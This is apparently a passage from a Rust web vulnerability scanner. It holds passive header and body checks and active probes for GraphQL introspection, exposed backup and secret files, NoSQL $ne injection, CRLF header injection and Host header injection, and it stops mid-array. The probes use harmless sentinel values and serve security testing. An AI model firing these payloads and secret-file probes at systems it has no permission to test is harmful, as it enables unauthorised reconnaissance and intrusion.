// Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬ GraphQL Probe (active) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

async fn check_graphql(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let graphql_paths = [
        "/graphql",
        "/api/graphql",
        "/v1/graphql",
        "/query",
        "/api/query",
        "/gql",
        "/api/gql",
        "/graphql/v1",
        "/graphql/v2",
        "/graph",
        "/api/graph",
        "/graphiql",
        "/playground",
    ];

    // Introspection query Ã¢â‚¬â€ minimal version
    let introspection_query = r#"{"query":"{ __schema { queryType { name } } }"}"#;
    // Injection probe Ã¢â‚¬â€ check if field errors reveal interesting info
    let injection_probe = r#"{"query":"{ __typename }"}"#;

    for path in &graphql_paths {
        let mut url = base_url.clone();
        url.set_path(path);

        // POST introspection
        let Ok(resp) = client
            .post(url.as_str())
            .header("Content-Type", "application/json")
            .body(introspection_query)
            .send()
            .await
        else {
            continue;
        };

        let status = resp.status().as_u16();
        let headers = resp.headers().clone();
        let raw = resp.text().await.unwrap_or_default();
        let cap = raw.len().min(max_body_bytes);
        let body = raw[..cap].to_string();

        // GraphQL introspection returns __schema / queryType in a data object
        if (status == 200 || status == 201)
            && body.contains("__schema")
            && body.contains("queryType")
        {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: "high".to_string(),
                url: url.to_string(),
                parameter: Some("POST body".to_string()),
                location: path.to_string(),
                evidence: format!(
                    "GraphQL introspection enabled at {path}. Response contains __schema/queryType. Schema exposure allows attackers to map all types and fields."
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
                evidence_request: Some(format_probe_request("POST", &url, Some(introspection_query))),
                evidence_response: Some(format_probe_response(status, &headers, &body, 2000)),
            });
            return findings; // one confirmed endpoint is enough
        }

        // Even if introspection is disabled, check for GraphQL endpoint presence
        // (error messages like "Must provide query string" or "Unexpected <EOF>")
        if status != 404
            && (body.contains("\"errors\"")
                && (body.contains("query")
                    || body.contains("syntax")
                    || body.contains("GraphQL")
                    || body.contains("graphql")))
        {
            // GraphQL exists but introspection might be disabled
            // Try the injection probe
            let Ok(probe_resp) = client
                .post(url.as_str())
                .header("Content-Type", "application/json")
                .body(injection_probe)
                .send()
                .await
            else {
                continue;
            };
            let probe_status = probe_resp.status().as_u16();
            let probe_headers = probe_resp.headers().clone();
            let probe_body = probe_resp.text().await.unwrap_or_default();
            if probe_body.contains("\"__typename\"") || probe_body.contains("\"data\"") {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: url.to_string(),
                    parameter: Some("POST body".to_string()),
                    location: path.to_string(),
                    evidence: format!(
                        "GraphQL endpoint detected at {path} (introspection disabled). Basic __typename query succeeded Ã¢â‚¬â€ endpoint is live and executable."
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format_probe_request("POST", &url, Some(injection_probe))),
                    evidence_response: Some(format_probe_response(
                        probe_status,
                        &probe_headers,
                        &probe_body,
                        2000,
                    )),
                });
                return findings;
            }
        }
    }

    findings
}

// Ã¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢Â
// NEW PASSIVE CHECKS
// Ã¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢Â

fn check_csp_unsafe(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let Some(csp) = header_value(&page.headers, "content-security-policy") else {
        return;
    };
    let csp_lower = csp.to_lowercase();

    let dangerous: &[(&str, &str)] = &[
        ("'unsafe-inline'", "allows inline script/style execution"),
        ("'unsafe-eval'", "allows eval() and similar functions"),
        ("'unsafe-hashes'", "allows hashed inline handlers"),
        ("data:", "data: URI as script/style source"),
    ];

    for directive in ["script-src", "default-src", "style-src", "connect-src"] {
        if let Some(pos) = csp_lower.find(directive) {
            let segment = &csp_lower[pos..];
            let end = segment.find(';').unwrap_or(segment.len());
            let dir_value = &segment[..end];
            if dir_value.contains("https://*")
                || dir_value.contains("http://*")
                || dir_value.contains(" * ")
                || dir_value.ends_with(" *")
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "high".to_string()),
                    url: page.url.to_string(),
                    parameter: Some(directive.to_string()),
                    location: "Content-Security-Policy header".to_string(),
                    evidence: format!("Wildcard (*) in {directive}: {}", sample(dir_value, 120)),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: None,
                    evidence_response: None,
                });
                return;
            }
        }
    }

    for (pattern, description) in dangerous {
        if csp_lower.contains(pattern) {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "high".to_string()),
                url: page.url.to_string(),
                parameter: Some((*pattern).to_string()),
                location: "Content-Security-Policy header".to_string(),
                evidence: format!(
                    "CSP contains {pattern} ({description}): {}",
                    sample(&csp, 180)
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
                evidence_request: None,
                evidence_response: None,
            });
            return;
        }
    }
}

fn check_sri_missing(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let doc = Html::parse_document(&page.body);
    let page_host = page.url.host_str().unwrap_or("");

    if let Ok(sel) = Selector::parse("script[src]") {
        for el in doc.select(&sel) {
            let src = el.value().attr("src").unwrap_or("");
            if (src.starts_with("http://") || src.starts_with("https://") || src.starts_with("//"))
                && !src.contains(page_host)
                && el.value().attr("integrity").is_none()
            {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "high".to_string()),
                    url: page.url.to_string(),
                    parameter: Some("integrity".to_string()),
                    location: format!("<script src=\"{}\">", sample(src, 80)),
                    evidence: format!(
                        "External script loaded without SRI integrity hash: {}",
                        sample(src, 120)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: None,
                    evidence_response: None,
                });
                return;
            }
        }
    }
}

fn check_sourcemap_exposed(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let patterns = ["//# sourceMappingURL=", "//@ sourceMappingURL="];
    for pat in patterns {
        if let Some(pos) = page.body.find(pat) {
            let rest = &page.body[pos + pat.len()..];
            let end = rest
                .find(['\n', '\r', ' ', '"', '\''])
                .unwrap_or(rest.len().min(200));
            let map_url = &rest[..end];
            if !map_url.is_empty() {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: rule
                        .confidence
                        .clone()
                        .unwrap_or_else(|| "medium".to_string()),
                    url: page.url.to_string(),
                    parameter: Some("sourceMappingURL".to_string()),
                    location: "Inline JavaScript".to_string(),
                    evidence: format!("Source map reference: {pat}{}", sample(map_url, 120)),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: None,
                    evidence_response: None,
                });
                return;
            }
        }
    }
}

fn check_debug_mode(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let debug_headers: &[(&str, &str)] = &[
        ("x-debug-token", "Symfony Profiler debug token"),
        ("x-debug-token-link", "Symfony Profiler link exposed"),
        ("x-debugkit-id", "Laravel DebugKit panel"),
        ("x-clockwork-id", "Clockwork profiler"),
        ("x-tideways-profile", "Tideways profiler"),
        ("server-timing", "Server-Timing reveals internal timing"),
    ];

    for (hdr, desc) in debug_headers {
        if let Some(val) = header_value(&page.headers, hdr) {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "high".to_string()),
                url: page.url.to_string(),
                parameter: Some((*hdr).to_string()),
                location: "HTTP response header".to_string(),
                evidence: format!("{hdr}: {val} Ã¢â‚¬â€ {desc}"),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
                evidence_request: None,
                evidence_response: None,
            });
            return;
        }
    }

    let body_lower = page.body.to_lowercase();
    let body_sigs: &[(&str, &str)] = &[
        ("django.template.debug", "Django template debug mode"),
        (
            "traceback (most recent call last)",
            "Python traceback in response",
        ),
        ("phpdebugbar", "PHP DebugBar toolbar exposed"),
        ("whoops!", "Whoops! error handler (PHP)"),
        ("app_debug=true", "APP_DEBUG=true in body"),
        ("<div id=\"symfony-toolbar\"", "Symfony web toolbar exposed"),
        ("\"debug\":true", "debug:true in JSON response"),
        ("stacktrace", "Stack trace in response body"),
    ];
    for (sig, desc) in body_sigs {
        if body_lower.contains(sig) {
            let idx = body_lower.find(sig).unwrap_or(0);
            let start = idx.saturating_sub(30);
            let end = (idx + 100).min(page.body.len());
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "medium".to_string()),
                url: page.url.to_string(),
                parameter: None,
                location: "Response body".to_string(),
                evidence: format!("{desc}: ...{}...", sample(&page.body[start..end], 150)),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
                evidence_request: None,
                evidence_response: None,
            });
            return;
        }
    }
}

fn check_cors_null_passive(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let acao = header_value(&page.headers, "access-control-allow-origin").unwrap_or_default();
    if acao.trim().eq_ignore_ascii_case("null") {
        findings.push(ScanFinding {
            id: rule.id.clone(),
            title: rule.title.clone(),
            severity: rule.severity.clone(),
            confidence: rule
                .confidence
                .clone()
                .unwrap_or_else(|| "high".to_string()),
            url: page.url.to_string(),
            parameter: Some("Access-Control-Allow-Origin".to_string()),
            location: "HTTP response header".to_string(),
            evidence:
                "Access-Control-Allow-Origin: null Ã¢â‚¬â€ sandboxed iframes can bypass CORS"
                    .to_string(),
            remediation: rule.remediation.clone(),
            references: rule.references.clone(),
            evidence_request: None,
            evidence_response: None,
        });
    }
}

fn check_email_disclosure(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let email_re =
        regex::Regex::new(r"[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}").expect("regex");
    let skip_domains = [
        "example.com",
        "test.com",
        "w3.org",
        "schema.org",
        "sentry.io",
        "fonts.googleapis",
        "cloudfront.net",
        "jquery.com",
    ];
    for mat in email_re.find_iter(&page.body) {
        let email = mat.as_str();
        if skip_domains
            .iter()
            .any(|d| email.ends_with(d) || email.contains(d))
        {
            continue;
        }
        let idx = mat.start();
        let before = &page.body[idx.saturating_sub(10)..idx];
        if before.contains("mailto:") {
            continue;
        }

        findings.push(ScanFinding {
            id: rule.id.clone(),
            title: rule.title.clone(),
            severity: rule.severity.clone(),
            confidence: rule
                .confidence
                .clone()
                .unwrap_or_else(|| "medium".to_string()),
            url: page.url.to_string(),
            parameter: None,
            location: "Response body".to_string(),
            evidence: format!("Email address found: {email}"),
            remediation: rule.remediation.clone(),
            references: rule.references.clone(),
            evidence_request: None,
            evidence_response: None,
        });
        return;
    }
}

fn check_internal_path_disclosure(
    page: &PageSnapshot,
    rule: &Rule,
    findings: &mut Vec<ScanFinding>,
) {
    let sigs: &[(&str, &str)] = &[
        (r"C:\Users\", "Windows user directory path"),
        (r"C:\inetpub\", "IIS web root path"),
        (r"C:\Windows\", "Windows system path"),
        ("/var/www/", "Linux web root path"),
        ("/home/", "Linux home directory path"),
        ("/usr/share/", "Linux share path"),
        ("/opt/", "Linux opt path"),
        ("/srv/", "Linux service path"),
        ("/app/", "Container app path"),
        ("/workspace/", "CI/dev workspace path"),
    ];

    for (pat, desc) in sigs {
        if page.body.contains(pat) {
            let idx = page.body.find(pat).unwrap_or(0);
            let start = idx.saturating_sub(10);
            let end = (idx + 120).min(page.body.len());
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: rule
                    .confidence
                    .clone()
                    .unwrap_or_else(|| "medium".to_string()),
                url: page.url.to_string(),
                parameter: None,
                location: "Response body".to_string(),
                evidence: format!("{desc}: ...{}...", sample(&page.body[start..end], 150)),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
                evidence_request: None,
                evidence_response: None,
            });
            return;
        }
    }
}

// Ã¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢Â
// NEW ACTIVE CHECKS
// Ã¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢ÂÃ¢â€¢Â

async fn check_backup_files(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let suffixes = [
        ".bak", ".old", ".orig", ".backup", ".tmp", ".save", "~", ".swp", ".swo", ".copy",
    ];
    let standalone_paths = [
        "/backup.zip",
        "/backup.tar.gz",
        "/backup.sql",
        "/dump.sql",
        "/db.sql",
        "/database.sql",
        "/site.zip",
        "/www.tar.gz",
        "/.git/config",
        "/.svn/entries",
        "/.DS_Store",
        "/web.config.bak",
        "/config.php.bak",
        "/.env.bak",
        "/.env.old",
        "/app.config.bak",
        "/settings.py.bak",
        "/config.yml.bak",
        "/wp-config.php.bak",
        "/configuration.php.bak",
    ];

    let current_path = base_url.path().to_string();
    for suffix in &suffixes {
        let mut probe = base_url.clone();
        probe.set_path(&format!("{current_path}{suffix}"));
        probe.set_query(None);
        let Ok(resp) = client.get(probe.as_str()).send().await else {
            continue;
        };
        let status = resp.status().as_u16();
        let headers = resp.headers().clone();
        if status == 200 {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let snippet = &body[..cap];
            if snippet.len() > 50 && !snippet.to_lowercase().contains("<html") {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: probe.to_string(),
                    parameter: None,
                    location: probe.path().to_string(),
                    evidence: format!(
                        "Backup file accessible (HTTP 200, {} bytes): {}",
                        snippet.len(),
                        sample(snippet, 100)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format_probe_request("GET", &probe, None)),
                    evidence_response: Some(format_probe_response(status, &headers, snippet, 2000)),
                });
                return findings;
            }
        }
    }

    for path in &standalone_paths {
        let mut probe = base_url.clone();
        probe.set_path(path);
        probe.set_query(None);
        let Ok(resp) = client.get(probe.as_str()).send().await else {
            continue;
        };
        let status = resp.status().as_u16();
        let headers = resp.headers().clone();
        if status == 200 {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let snippet = &body[..cap];
            if snippet.len() > 30 {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "high".to_string(),
                    url: probe.to_string(),
                    parameter: None,
                    location: path.to_string(),
                    evidence: format!(
                        "Sensitive/backup file accessible (HTTP 200): {}",
                        sample(snippet, 100)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format_probe_request("GET", &probe, None)),
                    evidence_response: Some(format_probe_response(status, &headers, snippet, 2000)),
                });
                return findings;
            }
        }
    }

    findings
}

async fn check_nosql_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let nosql_param_names = [
        "user", "username", "email", "password", "login", "name", "id", "search", "q", "filter",
    ];
    let error_sigs: &[&str] = &[
        "mongoerror",
        "bsontypeerror",
        "cast to objectid failed",
        "mongoservererror",
        "e11000 duplicate key",
        "invalid bson",
        "invalid operator",
        "unexpected token",
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            if nosql_param_names
                .iter()
                .any(|p| k.to_lowercase().contains(p))
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }
    for param in &nosql_param_names {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(20);

    for (url, orig_pairs, probe_key) in &cases {
        let ne_key = format!("{probe_key}[$ne]");
        let mut probe_url = url.clone();
        {
            let mut qp = probe_url.query_pairs_mut();
            qp.clear();
            for (k, v) in orig_pairs {
                if k == probe_key {
                    continue;
                }
                qp.append_pair(k, v);
            }
            qp.append_pair(&ne_key, "rulescan_nosql_xyz");
        }

        let mut baseline_url = url.clone();
        baseline_url
            .query_pairs_mut()
            .append_pair(probe_key, "rulescan_nosql_xyz");
        let Ok(bl_resp) = client.get(baseline_url.as_str()).send().await else {
            continue;
        };
        let bl_status = bl_resp.status().as_u16();

        let Ok(resp) = client.get(probe_url.as_str()).send().await else {
            continue;
        };
        let status = resp.status().as_u16();
        let headers = resp.headers().clone();
        let body = resp.text().await.unwrap_or_default();
        let cap = body.len().min(max_body_bytes);
        let body_str = &body[..cap];
        let body_lower = body_str.to_lowercase();

        for sig in error_sigs {
            if body_lower.contains(sig) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: probe_url.to_string(),
                    parameter: Some(ne_key.clone()),
                    location: "Query parameter".to_string(),
                    evidence: format!(
                        "NoSQL error '{sig}' with {probe_key}[$ne]=...: {}",
                        sample(body_str, 120)
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                    evidence_request: Some(format_probe_request("GET", &probe_url, None)),
                    evidence_response: Some(format_probe_response(
                        status, &headers, body_str, 2000,
                    )),
                });
                return findings;
            }
        }

        if bl_status >= 400 && status == 200 && body_str.len() > 200 {
            findings.push(ScanFinding {
                id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity.clone(),
                confidence: "medium".to_string(),
                url: probe_url.to_string(),
                parameter: Some(ne_key.clone()),
                location: "Query parameter".to_string(),
                evidence: format!(
                    "Possible NoSQL auth bypass: {probe_key}=nonexistentÃ¢â€ â€™{bl_status}, {probe_key}[$ne]=nonexistentÃ¢â€ â€™{status}"
                ),
                remediation: rule.remediation.clone(),
                references: rule.references.clone(),
                evidence_request: Some(format!(
                    "Control: GET {}\nProbe: GET {}",
                    baseline_url, probe_url
                )),
                evidence_response: Some(format_probe_response(status, &headers, body_str, 2000)),
            });
            return findings;
        }
    }

    findings
}

async fn check_crlf_inject(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let sentinel_header = "X-Rulescan-Injected";
    let sentinel_val = "crlf-ok";

    let payloads: &[&str] = &[
        "%0d%0aX-Rulescan-Injected:%20crlf-ok",
        "%0aX-Rulescan-Injected:%20crlf-ok",
        "%0d%0a%09X-Rulescan-Injected:%20crlf-ok",
        "%E5%98%8D%E5%98%8AX-Rulescan-Injected:%20crlf-ok",
        "%u000dX-Rulescan-Injected:%20crlf-ok",
    ];

    let common_params = [
        "url", "redirect", "return", "next", "goto", "dest", "callback", "path", "lang", "locale",
        "ref",
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }
    for param in &common_params {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    cases.truncate(15);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for payload in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.as_str()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            let headers = resp.headers().clone();
            for (hname, hval) in &headers {
                if hname.as_str().eq_ignore_ascii_case(sentinel_header)
                    && hval.to_str().unwrap_or("").contains(sentinel_val)
                {
                    findings.push(ScanFinding {
                        id: rule.id.clone(),
                        title: rule.title.clone(),
                        severity: rule.severity.clone(),
                        confidence: "high".to_string(),
                        url: probe_url.to_string(),
                        parameter: Some(probe_key.clone()),
                        location: "HTTP response headers".to_string(),
                        evidence: format!(
                            "CRLF injection confirmed: injected header '{sentinel_header}' appeared in response via '{probe_key}={payload}'"
                        ),
                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                        evidence_request: Some(format_probe_request("GET", &probe_url, None)),
                        evidence_response: Some(format_probe_response(status, &headers, "", 2000)),
                    });
                    break 'outer;
                }
            }
        }
    }

    findings
}

async fn check_host_header_inject(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let fake_host = "rulescan-probe.evil.invalid";
    let base = base_url.as_str().trim_end_matches('/');
    let target_urls = [
        base_url.to_string(),
        format!("{base}/reset-password"),
        format!("{base}/forgot-password"),
    ];

    // Sink patterns that indicate the reflected host is actually being used to
    // build a URL (redirect target, link, form action, cache key) rather than
    // merely echoed somewhere harmless like a debug/error dump.
    let url_sink_patterns = [
        format!("//{fake_host}"),
        format!("href=\"http://{fake_host}"),
        format!("href=\"https://{fake_host}"),
        format!("src=\"http://{fake_host}"),
        format!("src=\"https://{fake_host}"),
        format!("action=\"http://{fake_host}"),
